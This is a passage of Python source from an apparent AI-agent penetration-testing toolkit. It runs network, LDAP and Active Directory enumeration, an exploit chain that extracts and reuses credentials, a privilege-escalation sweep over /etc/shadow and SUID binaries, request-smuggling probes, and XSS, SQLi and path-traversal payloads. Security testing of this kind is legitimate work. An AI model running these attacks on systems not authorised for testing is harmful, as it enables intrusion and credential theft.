        community = re.sub(r'[^a-zA-Z0-9_-]', '', community)  # sanitize
        san_target = self._sanitize_shell_arg(target)
        results = []
        # snmpwalk
        out, err, code = self._ssh(
            f"snmpwalk -v2c -c {community} {san_target} 2>/dev/null | head -100",
            timeout=60)
        if out:
            results.append(f"=== SNMP Walk (community: {community}) ===\n{out}")
        # onesixtyone for community string brute
        out2, _, _ = self._ssh(
            f"onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt {san_target} 2>/dev/null",
            timeout=60)
        if out2:
            results.append(f"=== Community Brute ===\n{out2}")
        return True, self._truncate("\n".join(results) or "No SNMP response — service may not be running")

    def _tool_ldap_enum(self, args: dict) -> tuple[bool, str]:
        """Enumerate LDAP directory information."""
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        base_dn = args.get("base_dn", "")
        base_dn = re.sub(r'[^a-zA-Z0-9=,. -]', '', base_dn)  # sanitize
        san_target = self._sanitize_shell_arg(target)
        results = []
        # Anonymous LDAP bind
        if base_dn:
            out, err, code = self._ssh(
                f"ldapsearch -x -H ldap://{san_target} -b {self._sanitize_shell_arg(base_dn)} 2>/dev/null | head -200",
                timeout=60)
        else:
            out, err, code = self._ssh(
                f"ldapsearch -x -H ldap://{san_target} -s base namingContexts 2>/dev/null | head -100",
                timeout=60)
        results.append(out or err or "")
        # Try nmap LDAP scripts
        out2, _, _ = self._ssh(
            f"nmap -p 389,636 --script ldap-rootdse,ldap-search {san_target} 2>/dev/null | head -100",
            timeout=120)
        if out2:
            results.append(f"=== Nmap LDAP Scripts ===\n{out2}")
        return True, self._truncate("\n".join(results) or "LDAP not available on target")

    def _tool_ad_enum(self, args: dict) -> tuple[bool, str]:
        """Active Directory enumeration (users, Kerberos, BloodHound)."""
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        domain = args.get("domain", "")
        domain = re.sub(r'[^a-zA-Z0-9.-]', '', domain)  # sanitize
        san_target = self._sanitize_shell_arg(target)
        results = []
        # Kerbrute user enumeration
        if domain:
            out, _, _ = self._ssh(
                f"kerbrute userenum --dc {san_target} -d {domain} "
                f"/usr/share/seclists/Usernames/xato-net-10-million-usernames-dup.txt 2>/dev/null | head -50",
                timeout=120)
            if out:
                results.append(f"=== Kerbrute User Enum ===\n{out}")
        # rpcclient anonymous session
        out2, _, _ = self._ssh(
            f"rpcclient -U '' -N {san_target} -c 'enumdomusers;enumdomgroups;getdompwinfo' 2>/dev/null | head -100",
            timeout=60)
        if out2:
            results.append(f"=== RPC Enum ===\n{out2}")
        # crackmapexec SMB
        out3, _, _ = self._ssh(
            f"crackmapexec smb {san_target} 2>/dev/null | head -20",
            timeout=60)
        if out3:
            results.append(f"=== CrackMapExec ===\n{out3}")
        return True, self._truncate("\n".join(results) or "AD enumeration tools not available")

    # -- H1: GraphQL Introspection --

    # -- gRPC Reflection Testing --
    def _tool_grpc_test(self, args: dict) -> tuple[bool, str]:
        """Test gRPC endpoints for reflection and common security issues."""
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        port = args.get("port", "50051")
        safe_target = self._sanitize_shell_arg(target)
        safe_port = int(port) if str(port).isdigit() else 50051
        results = []

        # Check if grpcurl is available
        has_grpcurl, _, _ = self._ssh("which grpcurl 2>/dev/null", timeout=5)
        if has_grpcurl and has_grpcurl.strip():
            # Test gRPC reflection (lists all services)
            out, err, _ = self._ssh(
                f"grpcurl -plaintext {safe_target}:{safe_port} list 2>&1 | head -50",
                timeout=15)
            resp = out or err or ""
            if resp and "error" not in resp.lower() and "failed" not in resp.lower():
                results.append(f"[!!!] gRPC REFLECTION ENABLED at {target}:{safe_port}!")
                results.append(f"Services: {resp.strip()[:500]}")
                # Describe each service
                for svc in resp.strip().split("\n")[:5]:
                    svc = svc.strip()
                    if svc and not svc.startswith("grpc.reflection"):
                        desc_out, _, _ = self._ssh(
                            f"grpcurl -plaintext {safe_target}:{safe_port} describe {self._sanitize_shell_arg(svc)} 2>&1 | head -30",
                            timeout=10)
                        if desc_out:
                            results.append(f"\n[*] Service {svc}:\n{desc_out.strip()[:300]}")
            elif "connection refused" in resp.lower():
                results.append(f"[*] No gRPC service at {target}:{safe_port}")
            else:
                results.append(f"[*] gRPC reflection disabled at {target}:{safe_port} (good)")
        else:
            # Fallback: just probe the port
            out, _, _ = self._ssh(
                f"echo -ne '\\x00\\x00\\x00\\x00\\x00' | timeout 3 nc -w3 {safe_target} {safe_port} 2>&1 | head -5",
                timeout=10)
            if out and "PRI" not in out:
                results.append(f"[*] Port {safe_port} responds — install grpcurl for gRPC testing")
            else:
                results.append(f"[*] grpcurl not found — install with: go install github.com/fullstorydev/grpcurl/cmd/grpcurl@latest")

        return True, "\n".join(results)

    # -- H5: XXE Testing --

    # -- H4: File Upload Testing --
    def _tool_execute_exploit_chain(self, args: dict) -> tuple[bool, str]:
        """Agent-callable: deepen a CONFIRMED vuln into a full chain (e.g. sqli -> dump -> extract
        credentials -> login with them). The agent decides WHEN to call this — it stays an operator,
        the system just runs the multi-step escalation deterministically and reuses recovered creds."""
        eng = getattr(self, "_engine_ref", None)
        chain = getattr(eng, "_exploit_chain", None) if eng else None
        if not eng or not chain or not hasattr(chain, "execute_chain"):
            return False, "ExploitChain not available."
        url = args.get("url") or args.get("target") or ""
        category = (args.get("category") or "").lower().strip()
        # find the matching CONFIRMED finding (by category/url), else the most recent chainable one.
        finding = None
        _CHAINABLE = ("sqli", "lfi", "ssrf", "idor")
        for f in list(getattr(eng.kb, "findings", [])):
            fc = (getattr(f, "category", "") or "").lower()
            fu = getattr(f, "url", "") or ""
            if (not category or fc == category) and (not url or url in fu or fu in url):
                finding = f
                break
        if finding is None:
            for f in reversed(list(getattr(eng.kb, "findings", []))):
                if (getattr(f, "category", "") or "").lower() in _CHAINABLE:
                    finding = f
                    break
        cat = category or (getattr(finding, "category", "") or "sqli")
        turl = url or (getattr(finding, "url", "") or getattr(eng, "target", "") or "")
        if not turl:
            return False, "ERROR: need a url/target (or a confirmed finding to chain from)."
        fdict = {"category": cat, "url": turl,
                 "evidence": (getattr(finding, "evidence", "") or "") if finding else ""}

        async def _exec(tool_name, targs):
            try:
                _ok, _out = self.execute(tool_name, targs or {})
                return _out or ""
            except Exception as _e:
                return f"[chain-exec error: {_e}]"

        try:
            results = eng._run_async(chain.execute_chain(fdict, _exec), timeout=360)
        except Exception as e:
            return False, f"[exploit-chain] failed: {e}"
        if not results:
            return True, (f"[exploit-chain] no chain steps for '{cat}' on {turl} "
                          f"(not a chainable category, or no next step available).")
        got_creds = any(r.get("extracted_data", {}).get("credentials") for r in results)
        lines = [f"[exploit-chain] {cat} on {turl}: executed {len(results)} step(s)."]
        for r in results:
            lines.append(f"  - {r.get('step', '')}: {str(r.get('summary', ''))[:160]}")
        if got_creds:
            lines.append("[!!!] credentials extracted by the chain and reused in the login step.")
        return True, "\n".join(lines)

    def _tool_net_discover(self, args: dict) -> tuple[bool, str]:
        """Internal-network host discovery: nmap -sn (ping/ARP sweep) across a CIDR/range to enumerate
        LIVE hosts — the first step of a Nessus-style internal sweep after reaching a network. Gated
        to RFC1918 private ranges by default (set INTERNAL_SCAN_ALLOW_PUBLIC=true for an authorized
        public range). Follow up with nmap_scan per host, then service->CVE mapping."""
        import os as _os
        import ipaddress as _ipaddr
        target = (args.get("target") or args.get("cidr") or args.get("range") or "").strip()
        if not target:
            return False, "ERROR: provide a CIDR/range, e.g. {\"target\":\"192.168.1.0/24\"}"
        if not re.fullmatch(r"[0-9a-fA-F:.\-/ ,]+", target):
            return False, "ERROR: target must be an IP / CIDR / range (no hostnames for a sweep)."
        allow_public = _os.getenv("INTERNAL_SCAN_ALLOW_PUBLIC", "false").lower() in ("true", "1", "yes")
        try:
            first = target.replace(",", " ").split()[0].split("-")[0]
            net = _ipaddr.ip_network(first if "/" in first else first + "/32", strict=False)
            is_private = net.is_private
        except Exception:
            is_private = False
        if not is_private and not allow_public:
            return False, (f"[net_discover] '{target}' is not an RFC1918 private range — internal sweeps "
                           f"are gated to private ranges. Set INTERNAL_SCAN_ALLOW_PUBLIC=true to authorize "
                           f"an external range.")
        safe = self._sanitize_shell_arg(target)
        out, _e, _c = self._ssh(
            f"nmap -sn -n -T4 --min-parallelism 10 {safe} -oG - 2>/dev/null", timeout=180)
        hosts = []
        for line in (out or "").splitlines():
            if "Status: Up" in line or "Up" in line:
                m = re.search(r"Host:\s*([0-9a-fA-F:.]+)", line)
                if m:
                    hosts.append(m.group(1))
        if not hosts:
            fp, _fe, _fc = self._ssh(f"fping -a -g {safe} 2>/dev/null | head -256", timeout=120)
            hosts = [l.strip() for l in (fp or "").splitlines() if re.fullmatch(r"[0-9.]+", l.strip())]
        hosts = list(dict.fromkeys(hosts))
        if hosts:
            return True, (f"[net_discover] {len(hosts)} live host(s) on {target}:\n"
                          + "\n".join(f"  {h}" for h in hosts[:128])
                          + "\n\nNext: nmap_scan each host (-sV) for services, then let CVE mapping run.")
        return True, (f"[net_discover] no live hosts on {target} (hosts may block ping — try nmap_scan "
                      f"directly on a suspected host with -Pn).")

    def _tool_privesc_enum(self, args: dict) -> tuple[bool, str]:
        """Post-exploitation Linux privilege-escalation enumeration on a FOOTHOLD. Given creds (or a
        key already trusted by Kali), it runs a read-only high-ROI privesc sweep ON the target via
        Kali->target SSH (sudo -l, SUID/SGID, capabilities, cron, writable sensitive files, kernel)
        and surfaces the RED flags to triage first. AUTHORIZED targets only."""
        host = (args.get("host") or args.get("target") or "").strip()
        user = (args.get("user") or args.get("username") or "").strip()
        password = args.get("password", "")
        if not host or not user:
            return False, "ERROR: need host + user (and password, or a key Kali already trusts)."
        if not re.fullmatch(r"[0-9a-zA-Z:._\-]+", host) or not re.fullmatch(r"[0-9a-zA-Z._\-]+", user):
            return False, "ERROR: invalid host or user."
        sweep = (
            "echo '== id =='; id; "
            "echo '== sudo =='; sudo -n -l 2>/dev/null; "
            "echo '== SUID =='; find / -perm -4000 -type f 2>/dev/null | head -40; "
            "echo '== caps =='; getcap -r / 2>/dev/null | head -20; "
            "echo '== cron =='; cat /etc/crontab 2>/dev/null; ls -la /etc/cron.d 2>/dev/null; "
            "echo '== writable =='; find /etc -writable -type f 2>/dev/null | head -20; "
            "ls -la /etc/passwd /etc/shadow 2>/dev/null; "
            "echo '== kernel =='; uname -a; cat /etc/os-release 2>/dev/null | head -2"
        )
        ref = f"{user}@{host}"
        if password:
            cmd = (f"sshpass -p {self._sanitize_shell_arg(password)} ssh -o StrictHostKeyChecking=no "
                   f"-o ConnectTimeout=12 {self._sanitize_shell_arg(ref)} {self._sanitize_shell_arg(sweep)}")
        else:
            cmd = (f"ssh -o StrictHostKeyChecking=no -o BatchMode=yes -o ConnectTimeout=12 "
                   f"{self._sanitize_shell_arg(ref)} {self._sanitize_shell_arg(sweep)}")
        out, err, _c = self._ssh(cmd, timeout=90)
        raw = out or err or ""
        if not raw.strip() or "Permission denied" in raw or "Connection refused" in raw:
            return False, f"[privesc_enum] could not enumerate {ref} (auth failed / unreachable via Kali):\n{raw[:300]}"
        low = raw.lower()
        flags = []
        if "nopasswd" in low:
            flags.append("sudo NOPASSWD entry -> check GTFOBins for the allowed binary")
        for b in ("find", "nmap", "vim", "less", "awk", "env", "python", "python3", "perl",
                  "bash", "cp", "tar", "nano", "man", "docker", "gdb", "base64", "cat"):
            if re.search(rf"/{b}\b", raw.split("== caps ==")[0].split("== SUID ==")[-1] if "== SUID ==" in raw else ""):
                flags.append(f"SUID {b} -> likely GTFOBins root")
        if "cap_setuid" in low:
            flags.append("cap_setuid capability -> instant root (python/perl os.setuid)")
        if "cap_dac_read_search" in low or "cap_dac_override" in low:
            flags.append("cap_dac_* capability -> read/overwrite protected files")
        head = ("[privesc_enum] RED FLAGS: " + "; ".join(dict.fromkeys(flags))
                if flags else "[privesc_enum] no obvious quick-win; review the full sweep below.")
        return True, head + "\n\n" + self._truncate(raw, 3000)


    # -- H12: HTTP Method Testing --
    def _tool_http_methods_test(self, args: dict) -> tuple[bool, str]:
        """Test for dangerous HTTP methods."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        methods = ["GET", "POST", "PUT", "DELETE", "PATCH", "OPTIONS", "TRACE", "HEAD", "CONNECT"]
        
        results = []
        dangerous_found = []
        for method in methods:
            out, err, code = self._ssh(
                f"curl -s -o /dev/null -w '%{{http_code}}' -X {method} {self._sanitize_shell_arg(url)} 2>/dev/null",
                timeout=10)
            status = (out or err or "").strip()
            results.append(f"  {method}: {status}")
            if method in ("PUT", "DELETE", "TRACE", "CONNECT") and status in ("200", "201", "204", "405") and status != "405":
                dangerous_found.append(f"{method}={status}")
        
        # Also check OPTIONS for allowed methods
        out, err, code = self._ssh(
            f"curl -s -I -X OPTIONS {self._sanitize_shell_arg(url)} 2>/dev/null | grep -i 'allow'", timeout=10)
        if out:
            results.append(f"  Allow header: {out.strip()}")
        
        if dangerous_found:
            results.insert(0, f"[!] DANGEROUS METHODS ENABLED: {', '.join(dangerous_found)}")
        else:
            results.insert(0, "[*] No dangerous methods detected.")
        
        return True, "\n".join(results)

    # -- H12b: HTTP/2 Fingerprint --
    def _tool_http2_check(self, args: dict) -> tuple[bool, str]:
        """Check HTTP/2 support and detect protocol-level security issues."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        results = []

        # Check HTTP/2 support
        h2_supported = self._detect_http2(url)
        if h2_supported:
            results.append("[*] HTTP/2 SUPPORTED - enabling --http2 for all subsequent requests")
        else:
            results.append("[*] HTTP/2 not supported, using HTTP/1.1")

        # Check ALPN negotiation
        out, _, _ = self._ssh(
            f"curl -v --http2 {self._sanitize_shell_arg(url)} 2>&1 | grep -i 'ALPN\\|protocol\\|HTTP/'",
            timeout=15)
        if out:
            for line in out.strip().split("\n")[:5]:
                results.append(f"  {line.strip()}")

        # HTTP/2 specific: check for h2c (cleartext upgrade) support - potential downgrade
        out2, _, _ = self._ssh(
            f"curl -s --http2 -o /dev/null -w '%{{http_version}}' http://{url.split('//')[1] if '//' in url else url} 2>/dev/null",
            timeout=10)
        if out2 and out2.strip() == "2":
            results.append("[!] h2c (HTTP/2 cleartext) supported - potential downgrade attack vector!")

        return True, "\n".join(results)

    # -- H13: CRLF Injection Testing --

    # -- H14: Host Header Injection Testing --

    # -- H6: HTTP Request Smuggling --
    @staticmethod
    def _smuggle_verdict(timings: dict, min_delay: int = 5000) -> list:
        """Return [(vector, delta_ms)] for smuggling probes that hung >= min_delay beyond the
        keep-alive CONTROL/baseline. The control absorbs normal keep-alive wait, so only a
        smuggling-specific hang (the back-end blocking on un-sent body bytes) survives the
        differential — this is what avoids the keep-alive false positive."""
        refs = [v for k, v in timings.items() if k in ("CTRL", "BASE")]
        ref = max(refs) if refs else 0
        out = []
        for vec in ("CLTE", "TECL", "TETE"):
            t = timings.get(vec)
            if t is not None and (t - ref) >= min_delay:
                out.append((vec, t - ref))
        return out

    def _tool_smuggling_test(self, args: dict) -> tuple[bool, str]:
        """HTTP request smuggling — multi-vector, timing-differential. Sends CL.TE, TE.CL and an
        obfuscated TE.TE probe plus a keep-alive CONTROL, timing each with nc. A back-end that
        disagrees with the front-end on the body length blocks waiting for bytes, so the vulnerable
        vector hangs well beyond the control (which already absorbs keep-alive wait). This replaces
        the old single 'inconclusive' probe. Cleartext HTTP only (TLS needs a TLS-aware client)."""
        from urllib.parse import urlparse
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        pu = urlparse(url)
        host = self._sanitize_shell_arg((pu.hostname or "").strip())
        if not host:
            return False, "ERROR: invalid host"
        port = pu.port or (443 if pu.scheme == "https" else 80)
        tls_note = ""
        if pu.scheme == "https" or port == 443:
            tls_note = ("\n[!] HTTPS target — this nc probe speaks cleartext; confirm over 443 with a "
                        "TLS-aware smuggler (or Burp).")
        # Connection: close on EVERY probe is critical to the measurement: nc idles until the socket
        # closes, so under HTTP/1.1 keep-alive a well-formed request would linger to the -w cap and
        # flatten the timing differential (a real false negative — most servers keep-alive). With
        # close, a non-hanging request returns fast (the server closes right after responding) while a
        # genuinely smuggled vector still BLOCKS the back-end on un-sent body bytes -> only real
        # smuggling produces the delay, and a non-vulnerable server yields no differential (no FP).
        H = f"Host: {host}\\r\\nConnection: close"
        payloads = {
            # control: a well-formed POST -> returns fast; the baseline to subtract out.
            "CTRL": f"POST / HTTP/1.1\\r\\n{H}\\r\\nContent-Length: 4\\r\\n\\r\\ntest",
            "CLTE": f"POST / HTTP/1.1\\r\\n{H}\\r\\nContent-Length: 4\\r\\nTransfer-Encoding: chunked\\r\\n\\r\\n1\\r\\nA\\r\\nX",
            "TECL": f"POST / HTTP/1.1\\r\\n{H}\\r\\nContent-Length: 6\\r\\nTransfer-Encoding: chunked\\r\\n\\r\\n0\\r\\n\\r\\nX",
            "TETE": f"POST / HTTP/1.1\\r\\n{H}\\r\\nContent-Length: 4\\r\\nTransfer-Encoding: chunked\\r\\nTransfer-Encoding: xchunked\\r\\n\\r\\n1\\r\\nA\\r\\nX",
        }
        cmds = [f's=$(date +%s%3N); printf \'{pl}\' | timeout 20 nc -w 15 {host} {port} >/dev/null 2>&1; '
                f'e=$(date +%s%3N); echo "{name} $((e-s))"' for name, pl in payloads.items()]
        out, err, code = self._ssh(" ; ".join(cmds), timeout=100)
        timings = {}
        for ln in (out or "").splitlines():
            p = ln.split()
            if len(p) == 2 and p[1].lstrip("-").isdigit():
                timings[p[0]] = int(p[1])
        if not timings:
            return False, f"[smuggling] no timing data (nc/date unavailable or host unreachable). {(err or '')[:200]}"
        vulns = self._smuggle_verdict(timings)
        lines = ["[smuggling] timings(ms): " + ", ".join(f"{k}={v}" for k, v in timings.items()) + tls_note]
        if vulns:
            names = {"CLTE": "CL.TE", "TECL": "TE.CL", "TETE": "TE.TE (obfuscated)"}
            for vec, delta in vulns:
                lines.append(f"[!] LIKELY {names[vec]} request smuggling: the probe hung +{delta}ms beyond "
                             "the keep-alive control — the back-end waited for smuggled body bytes. "
                             "Confirm with a pipelined follow-up request.")
            return True, "\n".join(lines)
        lines.append("[*] No timing-differential smuggling signal across CL.TE / TE.CL / TE.TE.")
        return False, "\n".join(lines)

    # -- H7: Subdomain Takeover --
    def _tool_subdomain_takeover_test(self, args: dict) -> tuple[bool, str]:
        """Test for subdomain takeover via dangling CNAME."""
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        target = self._sanitize_shell_arg(target)
        
        out, err, code = self._ssh(
            f"dig CNAME {target} +short 2>/dev/null && "
            f"host {target} 2>/dev/null",
            timeout=30)
        
        result = out or err or ""
        takeover_indicators = [
            "nxdomain", "no such host", "not found",
            "herokucdn.com", "herokuapp.com", "github.io",
            "s3.amazonaws.com", "cloudfront.net",
            "azurewebsites.net", "trafficmanager.net",
            "shopify.com", "fastly.net", "ghost.io",
            "pantheon.io", "bitbucket.io", "surge.sh",
        ]
        
        results = [f"DNS for {target}:", result[:500]]
        cnames = [l.strip() for l in result.split("\n") if l.strip() and not l.startswith(";")]
        
        for cname in cnames:
            for indicator in takeover_indicators:
                if indicator in cname.lower():
                    results.append(f"[!] POTENTIAL SUBDOMAIN TAKEOVER: {target} -> {cname}")
                    results.append(f"  Service: {indicator}")
        
        return True, "\n".join(results)

    # -- H8: Cloud Misconfiguration Testing --
    def _tool_cloud_enum(self, args: dict) -> tuple[bool, str]:
        """Test for cloud misconfigurations (S3, Azure, GCP)."""
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        domain = self._sanitize_shell_arg(target.replace("https://", "").replace("http://", "").split("/")[0].split(":")[0])
        company = domain.split(".")[0]
        
        results = []
        # S3 bucket enumeration
        s3_names = [company, f"{company}-backup", f"{company}-dev", f"{company}-prod",
                    f"{company}-staging", f"{company}-assets", f"{company}-uploads"]
        
        for name in s3_names:
            out, err, code = self._ssh(
                f"curl -s -o /dev/null -w '%{{http_code}}' 'https://{name}.s3.amazonaws.com' 2>/dev/null",
                timeout=10)
            status = (out or err or "").strip()
            if status in ("200", "403"):
                results.append(f"[!] S3 bucket exists: {name}.s3.amazonaws.com (HTTP {status})")
                if status == "200":
                    results.append(f"  [!!!] PUBLICLY ACCESSIBLE!")
        
        # Azure blob
        out, err, code = self._ssh(
            f"curl -s -o /dev/null -w '%{{http_code}}' 'https://{company}.blob.core.windows.net' 2>/dev/null",
            timeout=10)
        status = (out or err or "").strip()
        if status != "000" and status != "":
            results.append(f"[*] Azure blob check: {company}.blob.core.windows.net (HTTP {status})")
        
        # GCP bucket
        out, err, code = self._ssh(
            f"curl -s -o /dev/null -w '%{{http_code}}' 'https://storage.googleapis.com/{company}' 2>/dev/null",
            timeout=10)
        status = (out or err or "").strip()
        if status in ("200", "403"):
            results.append(f"[!] GCP bucket exists: {company} (HTTP {status})")
        
        return True, "\n".join(results) if results else "[*] No cloud storage found."

    # -- H10: WebSocket Testing --
    def _tool_websocket_test(self, args: dict) -> tuple[bool, str]:
        """Test WebSocket endpoints for security issues with real connection testing."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        ws_url = url.replace("http://", "ws://").replace("https://", "wss://")
        safe_url = self._sanitize_shell_arg(url)
        safe_ws_url = self._sanitize_shell_arg(ws_url)
        results = []

        # Phase 1: HTTP upgrade handshake check
        out, err, code = self._ssh(
            f"curl -s -i -H 'Upgrade: websocket' -H 'Connection: Upgrade' "
            f"-H 'Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==' "
            f"-H 'Sec-WebSocket-Version: 13' {safe_url} 2>/dev/null | head -30",
            timeout=15)

        resp = out or err or ""
        ws_active = "101" in resp or "switching protocols" in resp.lower()

        if not ws_active:
            results.append("[*] No WebSocket upgrade response via curl.")
            # Try common WS paths
            from urllib.parse import urlparse
            parsed = urlparse(url)
            base = f"{parsed.scheme}://{parsed.netloc}"
            for path in ["/ws", "/websocket", "/socket.io/?EIO=4&transport=websocket", "/cable"]:
                probe_url = self._sanitize_shell_arg(base + path)
                o, _, c = self._ssh(
                    f"curl -s -o /dev/null -w '%{{http_code}}' -H 'Upgrade: websocket' "
                    f"-H 'Connection: Upgrade' -H 'Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==' "
                    f"-H 'Sec-WebSocket-Version: 13' {probe_url} 2>/dev/null",
                    timeout=10)
                if o and o.strip() == "101":
                    ws_active = True
                    ws_url = base.replace("http://", "ws://").replace("https://", "wss://") + path
                    safe_ws_url = self._sanitize_shell_arg(ws_url)
                    results.append(f"[!] WebSocket discovered at {ws_url}")
                    break
            if not ws_active:
                return True, "\n".join(results) if results else "[*] No WebSocket endpoints found."
        else:
            results.append(f"[!] WebSocket endpoint active at {url}")

        # Phase 2: CSWSH (Cross-Site WebSocket Hijacking)
        out2, _, _ = self._ssh(
            f"curl -s -i -H 'Upgrade: websocket' -H 'Connection: Upgrade' "
            f"-H 'Origin: https://evil.com' "
            f"-H 'Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==' "
            f"-H 'Sec-WebSocket-Version: 13' {safe_url} 2>/dev/null | head -30",
            timeout=15)
        resp2 = out2 or ""
        if "101" in resp2:
            results.append("[!!!] CSWSH VULNERABLE - WebSocket accepts cross-origin connections!")
        else:
            results.append("[+] Origin validation appears enforced (CSWSH not trivially exploitable)")

        # Phase 3: Real WebSocket connection + message injection via websocat
        has_websocat, _, _ = self._ssh("which websocat 2>/dev/null", timeout=5)
        if has_websocat and has_websocat.strip():
            # Send XSS/SQLi probe messages
            injection_payloads = [
                '<img src=x onerror=alert(1)>',
                "' OR 1=1 --",
                '{"__proto__":{"polluted":true}}',
                '../../../etc/passwd',
            ]
            for payload in injection_payloads:
                safe_payload = self._sanitize_shell_arg(payload)
                o, _, c = self._ssh(
                    f"echo {safe_payload} | timeout 5 websocat -n1 {safe_ws_url} 2>&1 | head -20",
                    timeout=10)
                resp_msg = o or ""
                if resp_msg.strip():
                    results.append(f"[*] WS response to injection probe: {resp_msg.strip()[:200]}")
                    if payload in resp_msg:
                        results.append(f"[!!!] WebSocket REFLECTS payload without sanitization: {payload[:60]}")
        else:
            # Fallback: Python one-liner for basic WS connect test
            py_script = (
                "import asyncio,websockets;"
                f"asyncio.run((lambda:websockets.connect('{ws_url}').__aenter__())())"
            )
            # Just test connectivity, don't run injection via python eval
            results.append("[*] websocat not found - skipping real WS message injection tests")

        # Phase 4: Check for insecure ws:// (non-TLS)
        if ws_url.startswith("ws://"):
            results.append("[!] WebSocket uses unencrypted ws:// - upgrade to wss://")

        return True, "\n".join(results)

    # -- H11: Race Condition Testing --
    def _tool_race_condition_test(self, args: dict) -> tuple[bool, str]:
        """Test for race condition vulnerabilities using HTTP/2 single-packet attack and concurrent requests."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        method = args.get("method", "GET")
        data = args.get("data", "")
        count = args.get("count", 10)
        cookie = self._get_cookie_flag()
        auth = self._get_auth_header_flags()
        safe_count = int(count)

        results = []

        # Strategy 1: HTTP/2 single-packet attack (most reliable for race conditions)
        # All requests sent in a single TCP packet via HTTP/2 multiplexing
        h2_check, _, _ = self._ssh(f"curl -s --http2 -o /dev/null -w '%{{http_version}}' {self._sanitize_shell_arg(url)} 2>/dev/null", timeout=10)
        h2_supported = h2_check and h2_check.strip() == "2"

        if h2_supported:
            results.append("[*] HTTP/2 supported - using single-packet attack technique")
            # Build parallel curl with --http2 for true single-packet
            parallel_args = []
            for i in range(safe_count):
                if method.upper() == "POST" and data:
                    parallel_args.append(f"curl -s --http2 -o /dev/null -w '%{{http_code}}\\n' -X POST -d {self._sanitize_shell_arg(data)} {self._sanitize_shell_arg(url)}{cookie}{auth}")
                else:
                    parallel_args.append(f"curl -s --http2 -o /dev/null -w '%{{http_code}}\\n' {self._sanitize_shell_arg(url)}{cookie}{auth}")
            # Use GNU parallel for truly simultaneous dispatch if available
            cmd = " & ".join(parallel_args) + "; wait"
            out, err, code = self._ssh(cmd, timeout=30)
        else:
            results.append("[*] HTTP/2 not supported - using HTTP/1.1 concurrent background requests")
            if method.upper() == "POST" and data:
                cmd = f"for i in $(seq 1 {safe_count}); do curl -s -o /dev/null -w '%{{http_code}}\\n' -X POST -d {self._sanitize_shell_arg(data)} {self._sanitize_shell_arg(url)}{cookie}{auth} & done; wait"
            else:
                cmd = f"for i in $(seq 1 {safe_count}); do curl -s -o /dev/null -w '%{{http_code}}\\n' {self._sanitize_shell_arg(url)}{cookie}{auth} & done; wait"
            out, err, code = self._ssh(cmd, timeout=30)

        resp = out or err or ""
        status_codes = [l.strip() for l in resp.split("\n") if l.strip()]
        results.append(f"[*] Sent {safe_count} concurrent requests to {url}")
        results.append(f"  Responses: {', '.join(status_codes[:20])}")

        unique = set(status_codes)
        if len(unique) > 2:
            results.append("[!] INCONSISTENT responses - possible race condition!")

        # Strategy 2: Check response body differences (TOCTOU detection)
        if method.upper() == "GET":
            bodies = []
            for i in range(min(3, safe_count)):
                bout, _, _ = self._ssh(
                    f"curl -s {self._sanitize_shell_arg(url)}{cookie}{auth} 2>/dev/null | md5sum",
                    timeout=10)
                bodies.append((bout or "").strip())
            unique_bodies = set(bodies)
            if len(unique_bodies) > 1:
                results.append("[!] Response body varies between identical requests - TOCTOU race condition likely!")

        return True, "\n".join(results)

    # -- H17: Deserialization Testing --
    def _tool_deserialization_test(self, args: dict) -> tuple[bool, str]:
        """Test for insecure deserialization. For .NET ViewState this ACTUALLY probes MAC
        validation by POSTing a tampered ViewState — instead of the old always-true string
        check ("MAC" not in html), which flagged RCE on every ASP.NET page (a false positive:
        an enabled MAC rejects tampering, so the vuln is NOT exploitable without the key)."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        results = []
        out, err, code = self._ssh(
            f"curl -s -i {self._sanitize_shell_arg(url)} 2>/dev/null | head -c 12000", timeout=15)
        resp = out or err or ""
        low = resp.lower()

        # Language-agnostic serialized-blob indicators (these are genuinely suspicious).
        for pat, msg in {
            "ro0ab": "Java serialization blob (rO0AB) — try ysoserial gadget chains.",
            "aced0005": "Java serialization blob (hex aced0005) — try ysoserial.",
            'o:8:"': "PHP serialized object — try phpggc gadget chains.",
            "__reduce__": "Python pickle __reduce__ — pickle RCE likely if you control the blob.",
        }.items():
            if pat in low:
                results.append(f"[!] {msg}")

        # .NET ViewState — determine MAC on/off by TAMPERING, not by guessing.
        m = re.search(r'__VIEWSTATE"[^>]*value="([^"]+)"', resp)
        if "__viewstate" in low and m:
            vs = m.group(1)
            tampered = (vs[:-4] + "AAAA") if len(vs) > 8 else (vs + "AAAA")
            post_out, _pe, _pc = self._ssh(
                "curl -s -i -m 15 -X POST --data-urlencode "
                f"'__VIEWSTATE={tampered}' {self._sanitize_shell_arg(url)} 2>/dev/null | head -c 4000",
                timeout=20)
            pr = (post_out or "").lower()
            # MAC-specific rejection => MAC is ON (secure). Generic titles alone are ambiguous.
            mac_on = any(s in pr for s in (
                "macvalidationerror", "validation of viewstate mac failed", "viewstate mac"))
            if mac_on:
                results.append("[i] .NET ViewState present, but MAC validation is ENABLED "
                               "(the tampered ViewState was rejected) — NOT exploitable for RCE "
                               "without the machineKey. Informational only, not critical.")
            else:
                results.append("[!] .NET ViewState present and NO MAC-validation error was seen on "
                               "tampering — MAC may be disabled. VERIFY MANUALLY before claiming RCE: "
                               "if MAC is off, craft a payload with ysoserial.net "
